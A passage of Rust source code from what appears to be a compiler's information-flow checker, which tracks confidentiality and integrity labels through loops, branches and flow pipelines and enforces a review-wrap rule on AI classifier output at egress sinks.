                    // read-back domain (`each cj in cron_list()` → `cj`
                    // is the cron domain for the body scope; the fork is
                    // scope-local — the domain does not escape the loop).
                    // №532: if-let, not a wildcard match — a new Expr
                    // shape rides the fail-closed default (no domain).
                    {
                        let domain = if let Expr::FnCall { name: callee, .. } = iterable {
                            READBACK_PAIRS
                                .iter()
                                .find(|p| p.source == callee.as_str())
                                .map(|p| p.domain.to_string())
                        } else {
                            readback_domain(iterable, ctx)
                        };
                        match domain {
                            Some(d) => {
                                ctx_body.readback_domains.insert(variable.clone(), d);
                            }
                            None => {
                                ctx_body.readback_domains.remove(variable);
                            }
                        }
                    }
                    walk_stmts(
                        body,
                        container,
                        &mut env_body,
                        origin_labels,
                        &mut ctx_body,
                        check,
                        violations,
                    );
                    // ── №951 (the threat-model row B5): FOLD THE BODY'S
                    // RAISES BACK, exactly as the `While` arm below does.
                    //
                    // Until this, the `each` fork was DISCARDED after the
                    // body walk, so any variable the body raised lost its
                    // label at loop exit. That is the audit's pin B5:
                    //   let mut acc = ""
                    //   each c in split(env("SP"), "") { acc = acc + c }
                    //   print(acc)                       // check passed
                    // The iterant itself stays scope-local (the №323 Each
                    // contract) — it is excluded from the fold, so the
                    // loop variable does not leak into the outer scope;
                    // everything else joins, which is the same
                    // conservative single-pass rule ADR-0154 §8 D1 states
                    // for `while`. One rule for both loop forms.
                    for (k, v) in env_body {
                        if &k == variable {
                            continue;
                        }
                        let merged = env.get(&k).cloned().unwrap_or_else(Label::bottom).join(&v);
                        env.insert(k, merged);
                    }
                }
                Statement::While {
                    condition, body, ..
                } => {
                    walk_expr(
                        condition,
                        container,
                        env,
                        origin_labels,
                        ctx,
                        check,
                        violations,
                    );
                    // Conservative single-pass join (ADR-0154 §8 D1): the
                    // body may raise labels; fold the raises back.
                    let mut env_body = env.clone();
                    // №387: the ctx fork is discarded (fail-closed) —
                    // loop-bound tokens/aliases do not escape the loop.
                    let mut ctx_body = ctx.clone();
                    walk_stmts(
                        body,
                        container,
                        &mut env_body,
                        origin_labels,
                        &mut ctx_body,
                        check,
                        violations,
                    );
                    for (k, v) in env_body {
                        let merged = env.get(&k).cloned().unwrap_or_else(Label::bottom).join(&v);
                        env.insert(k, merged);
                    }
                }
                Statement::IfElseBlock {
                    condition,
                    then_body,
                    else_ifs,
                    else_body,
                    ..
                } => {
                    walk_expr(
                        condition,
                        container,
                        env,
                        origin_labels,
                        ctx,
                        check,
                        violations,
                    );
                    // Branches fork from the entry env; merge on exit
                    // (componentwise, №323 rules). A closed merge (else
                    // present) drops the pre-branch value; an open merge
                    // keeps the entry env in the join.
                    let mut env_then = env.clone();
                    // №387: branch forks are conservative — branch-bound
                    // tokens/aliases do not escape (the entry ctx wins).
                    let mut ctx_then = ctx.clone();
                    walk_stmts(
                        then_body,
                        container,
                        &mut env_then,
                        origin_labels,
                        &mut ctx_then,
                        check,
                        violations,
                    );
                    let mut merged = env_then;
                    for (_, b) in else_ifs {
                        let mut env_b = env.clone();
                        let mut ctx_b = ctx.clone();
                        walk_stmts(
                            b,
                            container,
                            &mut env_b,
                            origin_labels,
                            &mut ctx_b,
                            check,
                            violations,
                        );
                        for (k, v) in env_b {
                            let m = merged
                                .get(&k)
                                .cloned()
                                .unwrap_or_else(Label::bottom)
                                .join(&v);
                            merged.insert(k, m);
                        }
                    }
                    if let Some(eb) = else_body {
                        let mut env_e = env.clone();
                        let mut ctx_e = ctx.clone();
                        walk_stmts(
                            eb,
                            container,
                            &mut env_e,
                            origin_labels,
                            &mut ctx_e,
                            check,
                            violations,
                        );
                        for (k, v) in env_e {
                            let m = merged
                                .get(&k)
                                .cloned()
                                .unwrap_or_else(Label::bottom)
                                .join(&v);
                            merged.insert(k, m);
                        }
                    } else {
                        // Open merge: the entry env survives.
                        for (k, v) in env.clone() {
                            let m = merged
                                .get(&k)
                                .cloned()
                                .unwrap_or_else(Label::bottom)
                                .join(&v);
                            merged.insert(k, m);
                        }
                    }
                    *env = merged;
                }
                Statement::IfThen {
                    condition, body, ..
                } => {
                    walk_expr(
                        condition,
                        container,
                        env,
                        origin_labels,
                        ctx,
                        check,
                        violations,
                    );
                    let mut env_t = env.clone();
                    // №387: conservative fork (branch-local ctx discarded).
                    let mut ctx_t = ctx.clone();
                    walk_stmts(
                        body,
                        container,
                        &mut env_t,
                        origin_labels,
                        &mut ctx_t,
                        check,
                        violations,
                    );
                    for (k, v) in env_t {
                        let m = env.get(&k).cloned().unwrap_or_else(Label::bottom).join(&v);
                        env.insert(k, m);
                    }
                }
                Statement::Return { value, .. } | Statement::ExprStmt { expr: value, .. } => {
                    walk_expr(value, container, env, origin_labels, ctx, check, violations);
                }
                Statement::Match {
                    scrutinee,
                    arms,
                    else_body,
                    ..
                } => {
                    walk_expr(
                        scrutinee,
                        container,
                        env,
                        origin_labels,
                        ctx,
                        check,
                        violations,
                    );
                    let mut merged = env.clone();
                    for arm in arms {
                        let body = match arm {
                            MatchArm::Exact(_, b)
                            | MatchArm::StartsWith(_, b)
                            | MatchArm::Contains(_, b)
                            | MatchArm::Compare(_, _, b) => b,
                        };
                        let mut env_b = env.clone();
                        // №387: match-arm ctx forks are conservative.
                        let mut ctx_b = ctx.clone();
                        walk_stmts(
                            body,
                            container,
                            &mut env_b,
                            origin_labels,
                            &mut ctx_b,
                            check,
                            violations,
                        );
                        for (k, v) in env_b {
                            let m = merged
                                .get(&k)
                                .cloned()
                                .unwrap_or_else(Label::bottom)
                                .join(&v);
                            merged.insert(k, m);
                        }
                    }
                    if let Some(eb) = else_body {
                        let mut env_e = env.clone();
                        let mut ctx_e = ctx.clone();
                        walk_stmts(
                            eb,
                            container,
                            &mut env_e,
                            origin_labels,
                            &mut ctx_e,
                            check,
                            violations,
                        );
                        for (k, v) in env_e {
                            let m = merged
                                .get(&k)
                                .cloned()
                                .unwrap_or_else(Label::bottom)
                                .join(&v);
                            merged.insert(k, m);
                        }
                    } else {
                        for (k, v) in env.clone() {
                            let m = merged
                                .get(&k)
                                .cloned()
                                .unwrap_or_else(Label::bottom)
                                .join(&v);
                            merged.insert(k, m);
                        }
                    }
                    *env = merged;
                }
                Statement::Memorize(m) => walk_expr(
                    &m.value,
                    container,
                    env,
                    origin_labels,
                    ctx,
                    check,
                    violations,
                ),
                Statement::Forget(f) => walk_expr(
                    &f.query,
                    container,
                    env,
                    origin_labels,
                    ctx,
                    check,
                    violations,
                ),
                Statement::Relate(r) => {
                    walk_expr(
                        &r.from,
                        container,
                        env,
                        origin_labels,
                        ctx,
                        check,
                        violations,
                    );
                    walk_expr(&r.to, container, env, origin_labels, ctx, check, violations);
                }
                Statement::Break | Statement::Continue => {}
            }
        }
    }

    let walk_container = |stmts: &[Statement],
                          container: &str,
                          params: &[crate::ast::Param],
                          violations: &mut Vec<SinkViolation>| {
        let mut env = seed.clone();
        for p in params {
            let l = match &p.label {
                Some(ann) => parse_label_ann(&ann.raw).unwrap_or_default(),
                None => Label::bottom(),
            };
            env.insert(p.name.clone(), l);
        }
        // №387: a fresh FlowCtx per container — the origin-kind
        // vocabulary rides inside (nested fns cannot capture locals).
        // №349: the duty-profile compile flags resolve ONCE per program
        // and ride the same ctx (the carrier is `profile duty`, №348).
        let mut ctx = FlowCtx {
            origin_kind_map: origin_kind_map.clone(),
            duty_materialization_denied,
            duty_surfaces_local_only,
            ..FlowCtx::default()
        };
        walk_stmts(
            stmts,
            container,
            &mut env,
            &origin_labels,
            &mut ctx,
            &check_calls,
            violations,
        );
    };

    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => {
                walk_container(
                    &p.body,
                    &format!("pattern {}", p.name),
                    &p.params,
                    &mut violations,
                );
            }
            Declaration::Tool(t) => {
                for m in &t.methods {
                    walk_container(
                        &m.body,
                        &format!("tool {}.{}", t.name, m.name),
                        &m.params,
                        &mut violations,
                    );
                }
            }
            Declaration::MlogServer(srv) => {
                for r in &srv.routes {
                    walk_container(
                        &r.body,
                        &format!("route {} {}", r.method, r.path),
                        &[],
                        &mut violations,
                    );
                }
                // №1035 (ADR-0227): the WS handler bodies join the walk.
                for body in srv.ws_bodies() {
                    walk_container(body, "ws handler", &[], &mut violations);
                }
            }
            Declaration::Hook(h) => {
                walk_container(
                    &h.body,
                    &format!("hook {:?}", h.phase),
                    &[],
                    &mut violations,
                );
            }
            Declaration::Test(t) => {
                walk_container(
                    &t.body,
                    &format!("test \"{}\"", t.name),
                    &[],
                    &mut violations,
                );
            }
            Declaration::Flow(f) => {
                // ── №965 (gh#1953, the B7 row — the owner decision
                // 13–14.11): the flow edge carries the step-return label.
                // The AXIS is the named owner choice — CONFIDENTIALITY
                // only; the integrity half is №966's measured package
                // (the idiom form), so this arm reads `seen.conf` and
                // never `seen.integrity` — a named choice in code, not a
                // side effect of the implementation.
                //
                // The pipeline step IS the flow's call site: the step's
                // param→sink facts (the №950 hook (б) machinery) are
                // re-decided here with the ACTUAL incoming edge label —
                // the refusal carries the inner sink's own class, the
                // №385 vocabulary stays frozen. The step's RETURN label
                // (the summary's return_internal, the №950 (а) half)
                // joins into the outgoing edge.
                //
                // The flow OUTPUT is the implicit print of the final
                // edge value (the threat-model row B7: «метка возврата
                // шага потока теряется на ребре ->») — gated as the
                // print channel it is, with the SAME frozen class.
                let env = seed.clone();
                let mut edge = expr_label(&f.source, &env);
                for step_name in &f.pipeline {
                    // ── №970 (issue #1974 — the B14 line, the red-team
                    // finding F2, p38_exec_step_stdout_display; form
                    // (ii), the owner decision 18.11): the builtin exec
                    // carrier as a pipeline step — the command's stdout
                    // is the textbook untrusted channel displayed on the
                    // flow edge. The join rides the SAME №967 gate
                    // below: the unannotated terminator refuses with the
                    // frozen class, `-> output<public, untrusted>` is
                    // the honest idiom claim, a weaker claim is the
                    // §12.2 mismatch. Zero corpus migration (measured:
                    // 0 exec-step carriers — the naryad's record).
                    if step_name == "exec" {
                        edge = edge.join(&crate::labels::Label {
                            user: Default::default(),
                            conf: crate::labels::Conf::Public,
                            integrity: crate::labels::Integrity::Untrusted,
                            consent: crate::labels::ConsentScope::default(),
                        });
                    }
                    if let Some(summary) = interproc_summary_of(step_name) {
                        if let Some(facts) = summary.param_sinks.first() {
                            for (sink, sink_arg, inner_reason, axis) in facts {
                                // ── №969 (gh#1969, ADR-0154 §13.8 п.6 — the
                                // SPLIT's second half): the two non-clearance
                                // facts re-decide with the ACTUAL incoming
                                // edge label — the same rule the pattern-call
                                // path runs (`semantic.rs`, the №965 hook (б)
                                // re-decide). The №965 skip is gone: the flow
                                // edge re-decides ALL the step's param→sink
                                // facts, the three families each with its own
                                // rule — duty-materialization fires on a
                                // PRIVATE edge (the duty profile's refusal,
                                // №349), untrusted-file-path on an UNTRUSTED
                                // one (the bytes-choice refusal), the
                                // clearance families through the frozen
                                // clearance_failure. The §13.5 open set is
                                // closed; the frozen vocabulary holds (§12.4
                                // — no new check_id).
                                let seen = axis.view(&edge);
                                let decided: Option<&'static str> = match *inner_reason {
                                    "duty-materialization" => (duty_materialization_denied
                                        && seen.conf == crate::labels::Conf::Private)
                                        .then_some("duty-materialization"),
                                    "untrusted-file-path" => (seen.integrity
                                        == crate::labels::Integrity::Untrusted)
                                        .then_some("untrusted-file-path"),
                                    _ => clearance_failure(sink, &seen),
                                };
                                if let Some(reason) = decided {
                                    violations.push(SinkViolation {
                                        container: format!("flow {}", f.name),
                                        fn_name: (*sink).to_string(),
                                        arg_index: *sink_arg,
                                        span: f.span.clone(),
                                        label: seen,
                                        reason,
                                        annotation: None,
                                    });
                                }
                            }
                        }
                        // №1033 (the red-team pass 02.12, p39/p41): the
                        // parameter's ANNOTATION rides the flow edge when
                        // the parameter reaches the return — the SAME twin
                        // rule the runtime seeding runs (the annotation
                        // joined into the parameter's label). The interproc
                        // summary probes the parameters to bottom, so the
                        // baseline output never sees the annotation;
                        // without this join a `String<public, exact_geo>`
                        // param returned verbatim makes the flow edge
                        // bottom and the terminator blind to the
                        // user-policy rows.
                        if summary.param_reaches_return.iter().any(|&r| r) {
                            if let Some(pat) = declarations.iter().find_map(|d| match d {
                                Declaration::Pattern(p) if p.name == *step_name => Some(p),
                                _ => None,
                            }) {
                                for (i, prm) in pat.params.iter().enumerate() {
                                    if summary
                                        .param_reaches_return
                                        .get(i)
                                        .copied()
                                        .unwrap_or(false)
                                    {
                                        if let Some(ann) = &prm.label {
                                            if let Ok(parsed) = parse_label_ann(&ann.raw) {
                                                edge = edge.join(&parsed);
                                            }
                                        }
                                    }
                                }
                            }
                        }
                        edge = edge.join(&summary.return_internal);
                    }
                }
                // ── №967 (gh#1954, ADR-0154 §13.8 — form (а), the owner
                // decision 16.11): the flow output is the print channel —
                // the integrity half (row B13) is now GATED, and the
                // §3 terminator annotation is the CHECKABLE idiom claim.
                //
                // Three layers, each named:
                // (1) the claim discipline (§12.2): a declared conf word
                //     other than `public` is the loud mismatch error —
                //     the annotation declares the INTEGRITY display
                //     intent and never waives the confidentiality half;
                // (2) the confidentiality half (№965, landed): a
                //     non-public edge refuses with the frozen class
                //     whether or not the terminator is annotated —
                //     PII_EGRESS_OUTPUT is not declareable away;
                // (3) the integrity half (row B13, this naryad): an
                //     UNANNOTATED edge failing the print clearance
                //     refuses through the SAME clearance_failure the
                //     real print sink answers to (the frozen classes —
                //     HTML_INJECTION for untrusted-public,
                //     PII_EGRESS_OUTPUT for private; §12.4 holds); a
                //     DECLARED edge passes only when the claim COVERS
                //     the computed edge — a declared `trusted` over an
                //     untrusted edge is the silencer attempt, refused
                //     loudly (the §13.4 criterion: the refusal stays
                //     readable to an author who did not declare the
                //     idiom, and the annotation cannot silence what the
                //     program computes).
                let declared = f
                    .output_ann
                    .as_ref()
                    .map(|ann| parse_label_ann(&ann.raw).ok());
                match (&f.output_ann, declared) {
                    (Some(ann), Some(Some(decl))) => {
                        if decl.conf != crate::labels::Conf::Public {
                            // (1) the claim discipline: the confidentiality
                            // half is not declareable — only `public` may
                            // stand on the output terminator.
                            violations.push(SinkViolation {
                                container: format!("flow {}", f.name),
                                fn_name: "print".to_string(),
                                arg_index: 0,
                                span: f.span.clone(),
                                label: edge.clone(),
                                reason: "output-claim-mismatch",
                                annotation: Some(ann.raw.clone()),
                            });
                        } else if edge.conf != crate::labels::Conf::Public {
                            // (2) the confidentiality half — unwaived by
                            // any annotation (№965).
                            violations.push(SinkViolation {
                                container: format!("flow {}", f.name),
                                fn_name: "print".to_string(),
                                arg_index: 0,
                                span: f.span.clone(),
                                label: edge.clone(),
                                reason: "private-egress",
                                annotation: None,
                            });
                        } else if decl.integrity == crate::labels::Integrity::Trusted
                            && edge.integrity == crate::labels::Integrity::Untrusted
                        {
                            // (3) the §12.2 mismatch: a declared set WEAKER
                            // than the computed edge — the silencer
                            // attempt, refused loudly.
                            violations.push(SinkViolation {
                                container: format!("flow {}", f.name),
                                fn_name: "print".to_string(),
                                arg_index: 0,
                                span: f.span.clone(),
                                label: edge.clone(),
                                reason: "output-claim-mismatch",
                                annotation: Some(ann.raw.clone()),
                            });
                        }
                        // else: the declared idiom COVERS the computed
                        // edge — the display is intended and honest.
                    }
                    (Some(_), Some(None)) => {
                        // The terminator annotation does not parse —
                        // already a loud SpannedError from
                        // validate_decl_labels; the clearance walk adds
                        // nothing (the parse error fires first).
                    }
                    (Some(_), None) => unreachable!("output_ann is Some ⇒ declared is Some"),
                    (None, _) => {
                        // The unannotated edge answers to the REAL print
                        // sink's clearance — both axes, the frozen
                        // classes (ADR-0154 §12.4).
                        if let Some(reason) = clearance_failure(FLOW_OUTPUT_SINK, &edge) {
                            violations.push(SinkViolation {
                                container: format!("flow {}", f.name),
                                fn_name: "print".to_string(),
                                arg_index: 0,
                                span: f.span.clone(),
                                label: edge.clone(),
                                reason,
                                annotation: None,
                            });
                        }
                    }
                }
                // №1033 (the red-team pass 02.12, p39/p41): the USER-
                // clearance matrix reaches the flow output terminator —
                // the one sink every flow ends with. The red-team
                // bypass: a declared `policy { sink print denies L; }`
                // was enforced on every explicit print but silently
                // defeated by RETURNING the protected value (the
                // terminator printed it with a green check, a green run
                // and a clean audit). The verdict fires on BOTH the
                // annotated and the unannotated terminator (the display
                // idiom covers the FIXED halves; the user policy is a
                // different layer — never waived by the annotation),
                // after the fixed verdict (one finding per site).
                if let Some(rr) = user_matrix.rows.get(FLOW_OUTPUT_SINK) {
                    if let Some(msg) = user_clearance_failure(rr, &edge, &user_matrix.ranks) {
                        violations.push(SinkViolation {
                            container: format!("flow {}", f.name),
                            fn_name: "print".to_string(),
                            arg_index: 0,
                            span: f.span.clone(),
                            label: edge.clone(),
                            reason: REASON_USER_CLEARANCE,
                            annotation: Some(msg),
                        });
                    }
                }
                // ── №1119 (issue #2330): the reserved `sealed` word on
                // the flow output terminator — the ONE sink every flow
                // ends with (the same bypass shape the №1033 red-team
                // pass closed for the policy rows). The verdict fires
                // on BOTH the annotated and the unannotated terminator:
                // the display idiom names the VOCABULARY, never a
                // release — the seal is the evaluator's capability and
                // no program row waives it (the strict reading of the
                // directive: the matrix refuses the word at the sinks;
                // the terminal print IS one). The word did not exist
                // before №1119, so no pre-existing program drifts.
                if edge.user.contains(RESERVED_SEALED_LABEL) {
                    violations.push(SinkViolation {
                        container: format!("flow {}", f.name),
                        fn_name: FLOW_OUTPUT_SINK.to_string(),
                        arg_index: 0,
                        span: f.span.clone(),
                        label: edge.clone(),
                        reason: REASON_USER_CLEARANCE,
                        annotation: Some(format!(
                            "[CLEARANCE] {} -> {} (the reserved `sealed` word — the sealed holdout content (№1119) may not cross a program sink: the seal is the evaluator's capability, no policy row or output annotation releases it)",
                            edge, FLOW_OUTPUT_SINK
                        )),
                    });
                }
            }
            _ => {}
        }
    }

    violations
}

// ── DenyEvent: handler scope + exhaustive matching (Наряд №392) ─────

// ── Наряд №1038 (ADR-0232 §2.4): the SAFETY_DOUBLES_REQUIRED invariant ──
//
// The AI-identifier safety invariant lives IN THE LANGUAGE: any egress
// of a value derived from `ai_vision_classify` through the guarded
// sinks must BE the `safety_review(payload, doubles, note)` wrap (or an
// alias of one). Unwrapped egress refuses LOUDLY at compile — the
// doubles and the "needs review" status cannot be silently dropped.
//
// The tracking is the conservative dataflow walk: a binding whose
// initializer references a classify-derived value stays derived; a
// `safety_review(...)` initializer (or a direct alias of one) stays
// WRAPPED — egressing the wrap is the invariant's escape hatch; any
// other transformation (a field/index projection, a concat, a call
// result) de-wraps. Sink-call subtrees do not propagate derivedness
// into their binding (the payload left the program; the sink check
// fires on the args themselves). The scope = the respond family (the
// family-head posture — every transport alias of the respond lane) and
// the two WebSocket delivery lanes of №1035. `print` stays out — the
// operator console is the review surface itself (ADR-0232 §2.4).

/// The egress sinks the invariant guards (ADR-0232 §2.4). Pub for the
/// property harness (the №1039 form: the sweep is generated FROM the
/// policy set).
pub const SAFETY_DOUBLES_SINKS: &[&str] = &[
    "respond",
    "respond_html",
    "respond_html_status",
    "respond_html_doc",
    "html_response",
    "ws_send",
    "ws_broadcast",
];

/// The derived-variable map: name → whether the binding currently holds
/// the `safety_review` WRAP (true = the wrapped carry, clean to egress).
type DerivedMap = BTreeMap<String, bool>;

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: the Declaration arms without a body (Flow is consumed by the fix-point below, the report-only shapes carry no statements) — no security decision reads them (docs/wildcard-tail-ledger.md)
pub fn check_safety_doubles(declarations: &[Declaration], errors: &mut Vec<SpannedError>) {
    // RT-1 closure (the red-team pass, №961): classify-derived data
    // crossing the pattern boundary THROUGH THE FLOW is tracked with a
    // fix-point. A pattern that contains the classify call (or that
    // produces derived data from derived parameters) marks the NEXT
    // pipeline step's parameters — and the branch targets' — as
    // derived-unwrapped; the egress checks then fire in the consuming
    // pattern. The intra-boundary lesson stands: the walk alone cannot
    // see across `pattern A -> pattern B`, the flow graph can.
    let mut pattern_decls: Vec<&crate::ast::PatternDecl> = Vec::new();
    let mut flow_decls: Vec<&crate::ast::FlowDecl> = Vec::new();
    for d in declarations {
        match d {
            Declaration::Pattern(p) => pattern_decls.push(p),
            Declaration::Flow(f) => flow_decls.push(f),
            _ => {}
        }
    }
    let by_name = |name: &str| pattern_decls.iter().find(|p| p.name == name);

    // Phase A: the direct classify sites produce derived output.
    let mut produces: BTreeSet<String> = pattern_decls
        .iter()
        .filter(|p| stmts_contain_classify(&p.body))
        .map(|p| p.name.clone())
        .collect();

    // Phase B: the fix-point over the flow graph. A pattern fed derived
    // data may itself produce derived data (its return re-emits it) —
    // the re-scan feeds the next iteration.
    let mut derived_params: BTreeMap<String, Vec<String>> = BTreeMap::new();
    loop {
        let mut grew = false;
        for flow in &flow_decls {
            // The channel walk: carrying = the current channel position
            // holds classify-derived data. A producing step sets it; a
            // pattern step CONSUMES it (its signature is marked — the
            // channel keeps flowing: the pattern may re-emit, the
            // fix-point re-scan closes that loop); a branch-def node
            // FORWARDS it to every branch target.
            let mut carrying = false;
            for step in flow.pipeline.iter() {
                let is_pattern = by_name(step).is_some();
                let mark = |name: &str,
                            derived_params: &mut BTreeMap<String, Vec<String>>,
                            grew: &mut bool| {
                    if let Some(p) = by_name(name) {
                        let entry = derived_params.entry(name.to_string()).or_default();
                        for param in &p.params {
                            // Conservative: the WHOLE signature is derived —
                            // the pipeline channel is positional and the
                            // extra arguments cannot be proven clean here.
                            if !entry.contains(&param.name) {
                                entry.push(param.name.clone());
                                *grew = true;
                            }
                        }
                    }
                };
                if is_pattern && produces.contains(step) {
                    carrying = true;
                    // A producing pattern may fan out through its own
                    // branch definitions — the targets receive it too.
                    if let Some((_, branches)) = flow.branch_defs.iter().find(|(n, _)| n == step) {
                        for b in branches {
                            mark(&b.target, &mut derived_params, &mut grew);
                        }
                    }
                    continue;
                }
                if carrying {
                    if is_pattern {
                        mark(step, &mut derived_params, &mut grew);
                    } else if let Some((_, branches)) =
                        flow.branch_defs.iter().find(|(n, _)| n == step)
                    {
                        // A branch-def node forwards the channel to every
                        // branch target (carrying stays true — the next
                        // steps on the pipeline may receive it as well).
                        for b in branches {
                            mark(&b.target, &mut derived_params, &mut grew);
                        }
                    }
                }
            }
        }
        let names: Vec<String> = derived_params.keys().cloned().collect();
        for name in names {
            if !produces.contains(&name) {
                if let Some(p) = by_name(&name) {
                    let mut dm: DerivedMap = BTreeMap::new();
                    for pn in derived_params.get(&name).cloned().unwrap_or_default() {
                        dm.insert(pn, false);
                    }
                    if stmts_produce_derived(&p.body, &dm) {
                        produces.insert(name.clone());
                        grew = true;
                    }
                }
            }
        }
        if !grew {
            break;
        }
    }

    // Phase C: the real walk — every pattern pre-seeded with its derived
    // parameters (unwrapped: the raw channel carries the derived data).
    for p in &pattern_decls {
        let mut dm: DerivedMap = BTreeMap::new();
        for pn in derived_params.get(&p.name).cloned().unwrap_or_default() {
            dm.insert(pn, false);
        }
        walk_safety_stmts(&p.body, &mut dm, errors);
    }
    for decl in declarations {
        match decl {
            Declaration::Tool(t) => {
                for m in &t.methods {
                    walk_safety_stmts(&m.body, &mut DerivedMap::new(), errors);
                }
            }
            Declaration::Test(t) => walk_safety_stmts(&t.body, &mut DerivedMap::new(), errors),
            Declaration::Hook(h) => walk_safety_stmts(&h.body, &mut DerivedMap::new(), errors),
            Declaration::OnDeny(d) => walk_safety_stmts(&d.body, &mut DerivedMap::new(), errors),
            Declaration::MlogServer(srv) => {
                for r in &srv.routes {
                    walk_safety_stmts(&r.body, &mut DerivedMap::new(), errors);
                }
                // №1035: the ws handler bodies are the ws_send /
                // ws_broadcast context — exactly where the invariant bites.
                for body in [&srv.on_ws_open, &srv.on_ws_message, &srv.on_ws_close]
                    .into_iter()
                    .flatten()
                {
                    walk_safety_stmts(body, &mut DerivedMap::new(), errors);
                }
            }
            _ => {}
        }
    }
}

/// `true` when the classify call appears anywhere in the statement tree
/// (the Phase A direct-producer mark; the RT-1 fix-point seed).
fn stmts_contain_classify(stmts: &[Statement]) -> bool {
    stmts.iter().any(stmt_contain_classify)
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: the Statement/Expr literal-and-op arms (Break/Continue/literals/HandleSource) carry no classify call and no return value — no security decision reads them (docs/wildcard-tail-ledger.md)
fn stmt_contain_classify(stmt: &Statement) -> bool {
    match stmt {
        Statement::LetBinding { value, .. } | Statement::Assign { value, .. } => {
            expr_contains_classify(value)
        }
        Statement::Each { iterable, body, .. }
        | Statement::EachWithIndex { iterable, body, .. } => {
            expr_contains_classify(iterable) || stmts_contain_classify(body)
        }
        Statement::While {
            condition, body, ..
        } => expr_contains_classify(condition) || stmts_contain_classify(body),
        Statement::IfElseBlock {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            expr_contains_classify(condition)
                || stmts_contain_classify(then_body)
                || else_ifs
                    .iter()
                    .any(|(c, b)| expr_contains_classify(c) || stmts_contain_classify(b))
                || else_body
                    .as_ref()
                    .map(|b| stmts_contain_classify(b))
                    .unwrap_or(false)
        }
        Statement::IfThen {
            condition, body, ..
        } => expr_contains_classify(condition) || stmts_contain_classify(body),
        Statement::Match {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            expr_contains_classify(scrutinee)
                || arms.iter().any(|a| stmts_contain_classify(a.body()))
                || else_body
                    .as_ref()
                    .map(|b| stmts_contain_classify(b))
                    .unwrap_or(false)
        }
        Statement::Return { value, .. } | Statement::ExprStmt { expr: value, .. } => {
            expr_contains_classify(value)
        }
        _ => false,
    }
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: the Statement/Expr literal-and-op arms (Break/Continue/literals/HandleSource) carry no classify call and no return value — no security decision reads them (docs/wildcard-tail-ledger.md)
fn expr_contains_classify(expr: &Expr) -> bool {
    match expr {
        Expr::FnCall { name, args, .. } => {
            name == "ai_vision_classify" || args.iter().any(expr_contains_classify)
        }
        Expr::QualifiedCall { args, .. } => args.iter().any(expr_contains_classify),
        Expr::FieldAccess { object, .. } | Expr::IndexAccess { object, .. } => {
            expr_contains_classify(object)
        }
        Expr::BinaryOp { left, right, .. } => {
            expr_contains_classify(left) || expr_contains_classify(right)
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            expr_contains_classify(condition)
                || expr_contains_classify(then_branch)
                || expr_contains_classify(else_branch)
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            expr_contains_classify(condition)
                || stmts_contain_classify(then_body)
                || else_ifs
                    .iter()
                    .any(|(c, b)| expr_contains_classify(c) || stmts_contain_classify(b))
                || else_body
                    .as_ref()
                    .map(|b| stmts_contain_classify(b))
                    .unwrap_or(false)
        }
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            expr_contains_classify(scrutinee)
                || arms.iter().any(|a| stmts_contain_classify(a.body()))
                || else_body
                    .as_ref()
                    .map(|b| stmts_contain_classify(b))
                    .unwrap_or(false)
        }
        Expr::Try { expr, .. } => expr_contains_classify(expr),
        Expr::List { items, .. } => items.iter().any(expr_contains_classify),
        Expr::StructLit { fields, .. } => fields.values().any(expr_contains_classify),
        _ => false,
    }
}

/// `true` when a `return` inside the body carries derived data (the
/// Phase B re-scan: a pattern fed derived parameters may re-emit them).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: the Statement/Expr literal-and-op arms (Break/Continue/literals/HandleSource) carry no classify call and no return value — no security decision reads them (docs/wildcard-tail-ledger.md)
fn stmts_produce_derived(stmts: &[Statement], derived: &DerivedMap) -> bool {
    stmts.iter().any(|stmt| match stmt {
        Statement::Return { value, .. } => expr_references_derived(value, derived),
        Statement::Each { body, .. } | Statement::EachWithIndex { body, .. } => {
            stmts_produce_derived(body, derived)
        }
        Statement::While { body, .. } => stmts_produce_derived(body, derived),
        Statement::IfElseBlock {
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            stmts_produce_derived(then_body, derived)
                || else_ifs
                    .iter()
                    .any(|(_, b)| stmts_produce_derived(b, derived))
                || else_body
                    .as_ref()
                    .map(|b| stmts_produce_derived(b, derived))
                    .unwrap_or(false)
        }
        Statement::IfThen { body, .. } => stmts_produce_derived(body, derived),
        Statement::Match {
            arms, else_body, ..
        } => {
            arms.iter()
                .any(|a| stmts_produce_derived(a.body(), derived))
                || else_body
                    .as_ref()
                    .map(|b| stmts_produce_derived(b, derived))
                    .unwrap_or(false)
        }
        _ => false,
    })
}

fn walk_safety_stmts(
    stmts: &[Statement],
    derived: &mut DerivedMap,
    errors: &mut Vec<SpannedError>,
) {
    for stmt in stmts {
        walk_safety_stmt(stmt, derived, errors);
    }
}

/// The binding propagation rule (ADR-0232 §2.4): the classify call
/// itself (the source) makes the target derived-unwrapped; a
/// `safety_review(...)` initializer makes it WRAPPED; anything
/// referencing a derived value stays derived (a direct alias of a
/// wrapped binding stays wrapped); a rebind to clean data clears.
fn propagate_binding(name: &str, value: &Expr, derived: &mut DerivedMap) {
    if expr_is_safety_review_call(value) {
        derived.insert(name.to_string(), true);
        return;
    }
    if expr_is_classify_call(value) {
        derived.insert(name.to_string(), false);
        return;
    }
    if expr_references_derived(value, derived) {
        let wrapped = matches!(value, Expr::Ident { name: v, .. } if derived.get(v) == Some(&true));
        derived.insert(name.to_string(), wrapped);
        return;
    }
    derived.remove(name);
}

/// `true` when the expression IS the `ai_vision_classify(...)` call —
/// the invariant's source form.
fn expr_is_classify_call(expr: &Expr) -> bool {
    matches!(expr, Expr::FnCall { name, .. } if name == "ai_vision_classify")
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: the Statement/Expr arms without nested calls (Break/Continue/literals) carry nothing to walk — no security decision reads them (docs/wildcard-tail-ledger.md)
fn walk_safety_stmt(stmt: &Statement, derived: &mut DerivedMap, errors: &mut Vec<SpannedError>) {
    match stmt {
        Statement::LetBinding { name, value, .. } | Statement::Assign { name, value, .. } => {
